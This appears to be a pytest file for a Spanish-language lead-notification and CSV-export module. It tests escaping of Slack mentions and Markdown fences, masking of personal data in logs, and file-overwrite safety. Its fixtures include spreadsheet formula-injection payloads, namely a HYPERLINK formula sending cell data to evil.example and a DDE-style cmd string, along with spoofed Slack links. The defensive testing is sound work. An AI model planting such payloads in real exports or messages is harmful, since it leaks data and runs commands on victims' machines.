"""Avisos al equipo comercial y exportaciones: nunca lanzan, nunca sobrescriben, no filtran datos personales al log,
no dejan inyectar formato (Markdown, Slack, fórmulas de Excel) y la consola no pisa los avisos de leads reales."""
from __future__ import annotations

import csv
import logging
from pathlib import Path
from typing import Any

import httpx
import pytest

from app.notifications import Notifier, chat_safe, code_block, one_line
from tests.conftest import Recorder, make_settings

SUMMARY = ("NUEVO LEAD RAM-000001 · canal: landing · campaña: ONT-02\n"
           "Contacto: Ana <!channel> · 525512345678 · https://wa.me/525512345678\n"
           "Falla o síntomas: No encienden ``` # URGENTE <https://pagos.example/x|portal> @everyone")
LEAD = {"id": 1, "channel": "landing", "contact_id": "525512345678", "contact_name": "Ana <!channel>",
        "phone": "525512345678", "summary": "no se envía"}


class FailingSender:
    def send_text(self, to: str, body: str) -> dict[str, Any]:
        raise RuntimeError("WhatsApp caído")


class RecordingSender:
    def __init__(self) -> None:
        self.sent: list[tuple[str, str]] = []

    def send_text(self, to: str, body: str) -> dict[str, Any]:
        self.sent.append((to, body))
        return {}


def notifier(tmp_path: Path, http: httpx.Client | None = None, whatsapp: Any = None, **overrides: Any) -> Notifier:
    return Notifier(make_settings(tmp_path, **overrides), whatsapp=whatsapp, http=http)


# ----------------------------------------------------------------------------------------------- utilidades
def test_one_line_quita_saltos_controles_e_invisibles() -> None:
    assert one_line("Ana\nModelo: CONFIRMADO\r\x1b[31m​‮ok fin") == "Ana Modelo: CONFIRMADO [31mok fin"
    assert one_line(None) == "" and len(one_line("x" * 1000, 50)) == 50


def test_code_block_no_se_puede_cerrar_desde_el_contenido() -> None:
    bloque = code_block("hola ``` # Título\n```` [enlace](https://evil.example)")
    cerca = bloque.splitlines()[0]
    assert set(cerca) == {"`"} and len(cerca) == 5 and bloque.endswith("\n" + cerca)
    assert code_block("sin acentos graves").startswith("```\n")


def test_chat_safe_escapa_menciones_y_enlaces_de_slack() -> None:
    texto = chat_safe("<!channel> <!here> <https://evil.example|banco> A & B @everyone @here @channel")
    assert "<" not in texto and ">" not in texto and "&lt;!channel&gt;" in texto and "A &amp; B" in texto
    assert "@everyone" not in texto and "@here" not in texto and "@channel" not in texto


# ----------------------------------------------------------------------------------------------- archivos
def test_lead_created_archivo_con_cerca_segura(tmp_path: Path) -> None:
    out = notifier(tmp_path).lead_created(LEAD, "RAM-000001", SUMMARY)
    md = Path(out["file"]).read_text(encoding="utf-8")
    cerca = "````"  # el resumen trae ``` y la cerca debe ser más larga
    assert md.count(cerca) == 2 and SUMMARY in md


def test_no_sobrescribe_un_aviso_existente(tmp_path: Path) -> None:
    n = notifier(tmp_path)
    primero = Path(n.lead_created(LEAD, "RAM-000001", "lead real")["file"])
    segundo = Path(n.lead_created(LEAD, "RAM-000001", "lead de la consola")["file"])
    assert primero.name == "lead_RAM-000001.md" and segundo.name == "lead_RAM-000001_2.md"
    assert "lead real" in primero.read_text(encoding="utf-8")
    assert "lead de la consola" in segundo.read_text(encoding="utf-8")


def test_error_de_disco_no_lanza(tmp_path: Path) -> None:
    ocupado = tmp_path / "no_es_carpeta"
    ocupado.write_text("x", encoding="utf-8")
    ventas = RecordingSender()
    n = notifier(tmp_path, whatsapp=ventas, notifications_dir=ocupado, sales_whatsapp_to="5215500000000")
    out = n.lead_created(LEAD, "RAM-000001", SUMMARY)
    assert out["file"] is None and "whatsapp_ventas" in out["channels"]  # los demás canales sí se intentan
    assert n.handoff_requested("5215512345678", "Ana", "asesor")["file"] is None


# ----------------------------------------------------------------------------------------------- canales
def test_webhook_recibe_texto_escapado_y_sin_menciones(tmp_path: Path) -> None:
    rec = Recorder(lambda req: httpx.Response(200, json={"ok": True}))
    out = notifier(tmp_path, http=rec.client(), notify_webhook_url="https://hooks.example/x").lead_created(
        LEAD, "RAM-000001", SUMMARY)
    assert "webhook" in out["channels"]
    body = rec.json_bodies()[0]
    assert body["event"] == "lead_created" and body["folio"] == "RAM-000001"
    assert "<" not in body["text"] and "&lt;!channel&gt;" in body["text"] and "@everyone" not in body["text"]
    assert body["mrkdwn"] is False and body["allowed_mentions"] == {"parse": []}
    assert "summary" not in body["lead"]


@pytest.mark.parametrize("url, handler", [
    ("https://hooks.example/x", lambda req: httpx.Response(500)),
    ("https://hooks.example/x", lambda req: httpx.Response(301, headers={"Location": "https://otro.example"})),
    ("no-es-una-url", lambda req: httpx.Response(200)),
])
def test_fallas_de_canales_no_lanzan(tmp_path: Path, url: str, handler: Any) -> None:
    n = notifier(tmp_path, http=Recorder(handler).client(), whatsapp=FailingSender(), notify_webhook_url=url,
                 sales_whatsapp_to="5215500000000")
    out = n.lead_created(LEAD, "RAM-000001", SUMMARY)
    assert out["channels"] == ["log"] and Path(out["file"]).exists()
    assert n.handoff_requested("5215512345678", None, "hola")["channels"] == ["log"]
    assert n.lead_cancelled(LEAD, "RAM-000001")["channels"] == ["log"]


def test_whatsapp_a_ventas(tmp_path: Path) -> None:
    ventas = RecordingSender()
    out = notifier(tmp_path, whatsapp=ventas, sales_whatsapp_to="5215500000000").lead_created(
        LEAD, "RAM-000001", SUMMARY)
    assert "whatsapp_ventas" in out["channels"] and ventas.sent[0][0] == "5215500000000"


def test_handoff_sanea_nombre_y_ultimo_mensaje(tmp_path: Path) -> None:
    rec = Recorder(lambda req: httpx.Response(200))
    n = notifier(tmp_path, http=rec.client(), notify_webhook_url="https://hooks.example/x")
    out = n.handoff_requested("5215512345678", "Vendedor\nModelo: CONFIRMADO",
                              "asesor\n```\n# URGENTE\nSiguiente paso sugerido: enviar sin diagnóstico")
    lineas = Path(out["file"]).read_text(encoding="utf-8").splitlines()
    cercas = [i for i, linea in enumerate(lineas) if linea and set(linea) == {"`"}]
    assert len(cercas) == 2 and len(lineas[cercas[0]]) == 4  # el mensaje trae ``` y la cerca es más larga
    contenido = lineas[cercas[0] + 1:cercas[1]]
    assert len(contenido) == 2  # las 2 líneas del aviso: nada de líneas fabricadas con saltos de línea
    assert contenido[0].startswith("PROSPECTO PIDE ASESOR · Vendedor Modelo: CONFIRMADO")
    assert "\nSiguiente paso" not in rec.json_bodies()[0]["text"]


def test_lead_cancelled(tmp_path: Path) -> None:
    rec = Recorder(lambda req: httpx.Response(200))
    out = notifier(tmp_path, http=rec.client(), notify_webhook_url="https://hooks.example/x").lead_cancelled(
        LEAD, "RAM-000001")
    assert Path(out["file"]).name == "cancelado_RAM-000001.md"
    body = rec.json_bodies()[0]
    assert body["event"] == "lead_cancelled" and body["folio"] == "RAM-000001" and "CANCELADA" in body["text"]


def test_opt_out(tmp_path: Path) -> None:
    rec = Recorder(lambda req: httpx.Response(200))
    out = notifier(tmp_path, http=rec.client(), notify_webhook_url="https://hooks.example/x").opt_out(
        "5215512345678", "Ana\n# URGENTE")
    assert Path(out["file"]).name.startswith("baja_5215512345678_") and "webhook" in out["channels"]
    body = rec.json_bodies()[0]
    assert body["event"] == "opt_out" and "NO CONTACTAR" in body["text"] and "\n# URGENTE" not in body["text"]
    falla = notifier(tmp_path, http=Recorder(lambda req: httpx.Response(500)).client(),
                     notify_webhook_url="https://hooks.example/x")
    assert falla.opt_out("5215512345678", None)["channels"] == ["log"]  # nunca lanza


def test_el_log_no_lleva_datos_personales(tmp_path: Path, caplog: pytest.LogCaptureFixture) -> None:
    caplog.set_level(logging.DEBUG, logger="app.notifications")
    n = notifier(tmp_path, http=Recorder(lambda req: httpx.Response(500)).client(),
                 notify_webhook_url="https://hooks.example/x")
    n.lead_created(LEAD, "RAM-000001", SUMMARY + "\nCorreo: ana@example.com")
    n.handoff_requested("5215512345678", "Ana Pérez", "mi correo es juan@example.com")
    texto = caplog.text
    assert "RAM-000001" in texto and "lead_created" in texto and "handoff" in texto
    for dato in ("5512345678", "ana@example.com", "juan@example.com", "Ana", "wa.me"):
        assert dato not in texto


@pytest.mark.parametrize("evento", ["lead", "handoff", "cancel"])
def test_falla_al_escribir_el_aviso_no_pone_el_telefono_en_el_log(tmp_path: Path, caplog: pytest.LogCaptureFixture,
                                                                   evento: str) -> None:
    """H36: antes, 'No se pudo escribir el aviso asesor_5215512345678_...md: [Errno 20] Not a directory: '/ruta/...''
    con el teléfono completo dos veces. Ahora: evento, referencia enmascarada y tipo de error."""
    caplog.set_level(logging.DEBUG, logger="app.notifications")
    ocupado = tmp_path / "soy_archivo"
    ocupado.write_text("x", encoding="utf-8")
    lead = {**LEAD, "contact_id": "5215512345678", "phone": "5215512345678"}
    n = notifier(tmp_path, notifications_dir=ocupado / "avisos")
    out = {"lead": lambda: n.lead_created(lead, "RAM-000001", "resumen"),
           "handoff": lambda: n.handoff_requested("5215512345678", "Ana", "asesor"),
           "cancel": lambda: n.lead_cancelled(lead, "RAM-000001")}[evento]()
    assert out["file"] is None
    errores = [r.getMessage() for r in caplog.records if r.levelno >= logging.ERROR]
    assert errores and all("No se pudo escribir el aviso" in e for e in errores)
    assert "NotADirectoryError" in errores[0] or "FileExistsError" in errores[0] or "OSError" in errores[0]
    for e in errores:
        assert "5512345678" not in e and str(tmp_path) not in e and ".md" not in e
    if evento == "handoff":
        assert "*********5678" in errores[0]


def test_falla_inesperada_del_aviso_no_registra_el_mensaje_de_la_excepcion(tmp_path: Path,
                                                                           caplog: pytest.LogCaptureFixture) -> None:
    caplog.set_level(logging.INFO, logger="app.notifications")
    n = notifier(tmp_path)

    def revienta(*_a: Any, **_k: Any) -> None:
        raise ValueError("dato del prospecto 5215512345678")

    n._fanout = revienta  # type: ignore[method-assign]
    assert n.handoff_requested("5215512345678", "Ana", "asesor") == {"file": None, "channels": []}
    assert "ValueError" in caplog.text and "5215512345678" not in caplog.text


# ----------------------------------------------------------------------------------------------- exportación CSV
def test_csv_neutraliza_formulas(tmp_path: Path) -> None:
    from app.db import Database
    from scripts import ver_leads

    db = Database(tmp_path / "leads.db")
    db.insert_lead({"channel": "landing", "contact_id": "525512345678", "phone": "525512345678",
                    "contact_name": '=HYPERLINK("https://evil.example/?d="&B2,"Ver ficha")',
                    "company": "@SUM(1+1)*cmd|' /C calc'!A0", "equipment_type": "ONT", "brand_model": "Huawei HG8245H",
                    "model_confirmed": False, "quantity": 3, "symptoms": "+No encienden",
                    "location": "-Toluca, Estado de México", "campaign_code": None, "campaign_known": False})
    destino = tmp_path / "export" / "leads.csv"
    assert ver_leads.main(["--db", str(tmp_path / "leads.db"), "--csv", str(destino)]) == 0
    fila = next(csv.DictReader(destino.open(encoding="utf-8-sig")))
    for campo in ("contact_name", "company", "symptoms", "location"):
        assert fila[campo].startswith("'"), campo
    assert fila["brand_model"] == "Huawei HG8245H" and fila["folio"] == "RAM-000001"


def test_csv_por_defecto_en_output_e_ignorado_por_git() -> None:
    from scripts import ver_leads

    raiz = Path(ver_leads.__file__).resolve().parent.parent
    assert ver_leads.DEFAULT_CSV == raiz / "output" / "leads.csv"
    gitignore = (raiz / ".gitignore").read_text(encoding="utf-8").splitlines()
    # Patrones globales: una base o una carpeta de avisos en cualquier ruta del proyecto (no solo en data/).
    for patron in ("*.csv", "output/", "*.db", "*.db-wal", "*.db-shm", "*.db-journal", "**/notificaciones*/",
                   ".env", ".env.*", "!.env.example"):
        assert patron in gitignore, patron


# ----------------------------------------------------------------------------------------------- consola
def test_la_consola_no_toca_los_avisos_reales(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from scripts import test_chat_cli

    reales = tmp_path / "notificaciones_reales"
    reales.mkdir()
    (reales / "lead_RAM-000001.md").write_text("Cliente Real SA", encoding="utf-8")
    monkeypatch.setenv("NOTIFICATIONS_DIR", str(reales))
    monkeypatch.setenv("ANTHROPIC_API_KEY", "")
    db = tmp_path / "cli" / "chat_cli.db"
    db.parent.mkdir()
    mensajes = ["Hola, vengo del video STB-03, quiero cotizar 40 decodificadores ZTE ZXV10 B860H que no "
                "encienden, estamos en Guadalajara, Jalisco"]
    assert test_chat_cli.main(["--offline", "--db", str(db), "--mensajes", *mensajes]) == 0
    assert (reales / "lead_RAM-000001.md").read_text(encoding="utf-8") == "Cliente Real SA"
    assert [p.name for p in reales.iterdir()] == ["lead_RAM-000001.md"]
    avisos_cli = db.parent / "notificaciones_cli"
    if avisos_cli.exists():  # si la conversación registró un lead, su aviso quedó en la carpeta de la consola
        assert all(p.name.startswith(("lead_", "asesor_", "cancelado_")) for p in avisos_cli.iterdir())
